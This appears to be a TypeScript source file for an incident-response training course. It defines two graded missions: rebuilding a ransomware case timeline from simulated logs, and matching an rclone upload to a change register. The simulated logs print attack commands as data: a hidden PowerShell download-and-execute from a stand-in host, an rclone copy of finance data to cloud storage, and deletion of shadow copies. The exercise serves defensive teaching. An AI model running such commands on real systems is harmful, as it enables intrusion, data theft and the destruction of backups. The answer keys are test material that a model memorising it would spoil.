/**
 * ransomware-full-lifecycle: the room's practical missions.
 *
 *  - rw-mx1 (SIGNATURE) "Build the Case Timeline": the case's records from five sources, out of
 *    order. The learner finds patient zero, the first attacker action, the first lateral move and
 *    the dwell time, then writes the SITREP timeline with one ATT&CK technique per stage.
 *  - rw-mx2 "Which Change Covers the Upload?": before the retro-hunt verdict the learner matches
 *    the rclone run to the change register (near misses).
 */
import type { MissionTask } from "../types";

const MENTOR = "Elodie Kamau";

export const RW_MX1: MissionTask = {
  type: "mission",
  id: "rw-mx1",
  heading: "Build the Case Timeline",
  mentor: MENTOR,
  story: "14 April, 08:30 UTC. Encryption is contained. The executives meet at 09:00 and Elodie needs the SITREP timeline: how they got in, how long they were inside, where they went and when each stage started. The records below come from five sources and arrived in the case file in no particular order. All times are UTC.",
  objective: "Order the case records, find patient zero, the first attacker action, the first lateral move and the dwell time, and write the SITREP timeline.",
  artifacts: [
    {
      id: "records",
      title: "Case file INC-7731, records as collected (UTC)",
      format: "mono",
      body: [
        "[A] Falcon  2026-04-14 04:51:07  SRV-FILES-04  ProcessRollup2  rclone.exe copy \\\\SRV-FILES-04\\Shared\\Finance-Q4 gdrive-sync:archive  user NEXACORP\\j.reyes",
        "[B] Exchange message trace  2026-04-11 09:12:40  Recipient j.reyes@nexacorp.example  Subject \"Updated: Q2 vendor review (invite)\"  Status Delivered",
        "[C] Security 4698  2026-04-14 06:52:13  140 hosts  Task \\Microsoft\\Windows\\WindowsUpdate\\wuauclt32Check  RunAs SYSTEM  Trigger 07:00",
        "[D] Falcon  2026-04-11 09:31:55  WKS-IT-0417  ProcessRollup2  powershell.exe -w hidden -c \"iwr hxxps://vendor-review.example/i.ps1 | iex\"  parent explorer.exe  user NEXACORP\\j.reyes",
        "[E] Security 4624  2026-04-14 03:20:41  SRV-FILES-04  LogonType 3  TargetUserName j.reyes  IpAddress 10.20.4.117 (WKS-IT-0417)",
        "[F] Falcon  2026-04-14 02:47:18  WKS-IT-0417  FalconProcessHandleOpDetectInfo  TargetProcess lsass.exe  user NEXACORP\\j.reyes",
        "[G] System 7045  2026-04-14 03:20:44  SRV-FILES-04  Service PSEXESVC  ImagePath %SystemRoot%\\PSEXESVC.exe",
        "[H] Falcon  2026-04-14 07:12:05  WKS-HR-0233 (and 60 more)  wuauclt32.exe  files renamed to .a8f2e91c",
        "[I] Falcon  2026-04-11 09:32:20  WKS-IT-0417  ScheduledTaskRegistered  \\OneDriveUpdateCheck  every 4 hours  user NEXACORP\\j.reyes",
        "[J] Falcon  2026-04-14 07:01:31  WKS-HR-0233  vssadmin.exe delete shadows /all /quiet  user NT AUTHORITY\\SYSTEM",
      ].join("\n"),
    },
  ],
  steps: [
    {
      kind: "fields", id: "order", xp: 35,
      prompt: "1. Put the records in time order.\n2. Find the first host the attacker ran code on, and when.\n3. Find the first host reached from it.\n4. Work out the dwell time: from the first attacker action to the encryption trigger, in whole hours.",
      artifactIds: ["records"],
      fields: [
        { id: "p0", label: "Patient zero (host)", format: "host", accept: ["WKS-IT-0417"], coach: "Where did attacker-controlled code first run?" },
        {
          id: "first", label: "First attacker action (UTC)", format: "utc",
          accept: ["2026-04-11 09:31"],
          coach: "The delivery is not an action on a host. When did the attacker's code first run?",
          traps: [{ value: "2026-04-11 09:12", say: "That is the invite being delivered. Nothing ran until the user opened it: the first execution is the hidden PowerShell." }, { value: "2026-04-14 02:47", say: "The LSASS access is the first thing that alerted loudly, not the first thing the attacker did. Look three days earlier." }],
        },
        {
          id: "lateral", label: "First host reached by lateral movement", format: "host",
          accept: ["SRV-FILES-04"],
          coach: "A network logon from patient zero followed three seconds later by a remote service install.",
        },
        {
          id: "dwell", label: "Dwell time to the encryption trigger (hours)", format: "int", tolerance: 1,
          accept: ["69"],
          coach: "From the first execution on 11 April to the 07:00 trigger on 14 April.",
          traps: [{ value: "4", say: "That counts from the credential theft. The attacker was inside since 11 April." }],
        },
      ],
      hint: "Sort by date first, then by time. Separate what reached the user from what ran on a host, and what ran on a host from what moved to another.",
      where: "Every record's date and time; the host and user on each line.",
      worked: "B 11 Apr 09:12 invite delivered; D 09:31 hidden PowerShell on WKS-IT-0417 (first execution); I 09:32 scheduled task (persistence). Then nothing for three days, until F 14 Apr 02:47 LSASS access; E and G 03:20 network logon and PSEXESVC on SRV-FILES-04 (first lateral move); A 04:51 rclone; C 06:52 tasks pushed to 140 hosts; J 07:01 shadow copies deleted; H 07:12 encryption detected. 11 Apr 09:31 to 14 Apr 07:00 is 69 hours and 29 minutes.",
      debrief: "The loud part of this attack lasted four hours. The attacker was inside for almost three days before it, through a scheduled task nobody had looked at. That gap is the most important line in the SITREP, because it decides how far back the scope has to reach.",
    },
    {
      kind: "report", id: "sitrep", xp: 35,
      prompt: "Write the SITREP timeline for the 09:00 meeting: one line per stage with its time and ATT&CK technique, then the status.",
      slots: [
        {
          id: "timeline", label: "Timeline (one line per stage, with technique IDs)", maxWords: 120, placeholder: "11 Apr 09:12 phishing invite (T1566) ... 09:31 ... 14 Apr 02:47 ...",
          checks: [
            { label: "Initial access by phishing", anyOf: ["T1566"] },
            { label: "Persistence by scheduled task", anyOf: ["T1053"] },
            { label: "Credential dumping", anyOf: ["T1003"] },
            { label: "Lateral movement", anyOf: ["T1021", "T1569", "T1570"] },
            { label: "Exfiltration to cloud storage", anyOf: ["T1567"] },
            { label: "Inhibit recovery", anyOf: ["T1490"] },
            { label: "Encryption", anyOf: ["T1486"] },
          ],
        },
        {
          id: "status", label: "Status and what it means", maxWords: 60, placeholder: "Inside since 11 Apr ..., scope ...",
          checks: [
            { label: "Dwell time", anyOf: ["69", "three days", "3 days", "almost three days"] },
            { label: "Patient zero", anyOf: ["WKS-IT-0417"] },
            { label: "Scope must reach back to the first execution", anyOf: ["11 Apr", "11 April", "back to"] },
          ],
        },
      ],
      solution: {
        slots: {
          timeline: "11 Apr 09:12 invite delivered to j.reyes (T1566.002). 09:31 hidden PowerShell on WKS-IT-0417 (T1059.001). 09:32 scheduled task OneDriveUpdateCheck (T1053.005). 14 Apr 02:47 LSASS access (T1003.001). 03:20 logon and PsExec to SRV-FILES-04 (T1021.002, T1569.002). 04:51 rclone of Finance-Q4 to cloud (T1567.002). 06:52 tasks pushed to 140 hosts (T1053.005). 07:01 shadow copies deleted (T1490). 07:12 encryption (T1486).",
          status: "Attacker inside for 69 hours from WKS-IT-0417 before the 07:00 trigger. Encryption is contained; scope and log review must reach back to 11 Apr 09:31, and the OneDriveUpdateCheck task must be hunted fleet-wide.",
        },
      },
      hint: "Each line: time, host, what happened, technique. The status line says how long they were in and what that means for scope.",
      where: "Your ordered records and this room's readings on each stage.",
      worked: "Timeline: 11 Apr 09:12 T1566.002; 09:31 T1059.001; 09:32 T1053.005; 14 Apr 02:47 T1003.001; 03:20 T1021.002 and T1569.002; 04:51 T1567.002; 06:52 T1053.005; 07:01 T1490; 07:12 T1486.\nStatus: inside 69 hours from WKS-IT-0417; contained; scope back to 11 Apr; hunt the persistence task fleet-wide.",
      debrief: "Mapping each stage to its technique inside the timeline, rather than as a separate exercise, is how the mapping gets used: the executives see what happened and when, and the detection team sees which stages had no alert until it was too late.",
    },
  ],
};

export const RW_MX2: MissionTask = {
  type: "mission",
  id: "rw-mx2",
  heading: "Which Change Covers the Upload?",
  mentor: MENTOR,
  story: "Retro-hunt, 16 April. A Falcon Exfiltration-to-Cloud-Storage detection from 2 March 23:10 UTC on SRV-ARCHIVE-02: rclone.exe from C:\\Program Files\\RecordsMigration, parent MigrationScheduler.exe, user svc-migrate, copying D:\\Archive\\Legacy-Projects to the remote sharepoint-nexacorp. Elodie: \"The last rclone was the attack. Before you call this one anything, find the change that covers this server, account and destination, if one exists.\"",
  objective: "Name the change that covers the 2 March rclone run on SRV-ARCHIVE-02, or none.",
  artifacts: [
    {
      id: "chg",
      title: "Change register, data moves (extract; times UTC)",
      format: "mono",
      body: [
        "Change    | Description                                           | Server          | Account       | Destination                       | Window                        | State",
        "CHG-40862 | Retire legacy archive: delete after migration         | SRV-ARCHIVE-02  | svc-migrate   | n/a                               | from 1 Jun 2026               | Scheduled",
        "CHG-40881 | FY25 records migration of legacy project archive      | SRV-ARCHIVE-02  | svc-migrate   | NexaCorp SharePoint tenant        | nightly 23:00, 15 Feb-30 Apr  | Implementing",
        "CHG-40903 | Finance share copy to SharePoint for audit            | SRV-FILES-04    | svc-migrate   | NexaCorp SharePoint tenant        | 10-12 Mar                     | Closed",
      ].join("\n"),
    },
  ],
  steps: [
    {
      kind: "fields", id: "cover", xp: 20,
      prompt: "1. Note the server, account, destination and time of the run.\n2. Find the change whose server, destination and window all fit.\n3. Enter its number, or none.",
      artifactIds: ["chg"],
      fields: [
        {
          id: "chg", label: "Covering change (number, or none)", format: "text",
          accept: ["CHG-40881"],
          coach: "Same account in all three. Server, destination and window decide.",
          traps: [
            { value: "CHG-40903", say: "That copy was on SRV-FILES-04 in March 10 to 12. The run is on SRV-ARCHIVE-02 on 2 March." },
            { value: "CHG-40862", say: "That change deletes the archive from June. It authorizes no upload." },
            { value: "none", say: "One change fits the server, the destination and a 23:00 run on 2 March." },
          ],
        },
      ],
      hint: "Read every column. The account alone matches all three.",
      where: "Server, Destination, Window and State.",
      worked: "CHG-40881 covers SRV-ARCHIVE-02 and svc-migrate uploading to the company's SharePoint tenant nightly at 23:00 from 15 February to 30 April, and is being implemented. 40903 was another server on other dates; 40862 is a later deletion.",
      debrief: "Same tool, same detection family, and a different answer, because the record fits this run on every column. The attack's rclone had no record at all.",
    },
  ],
};
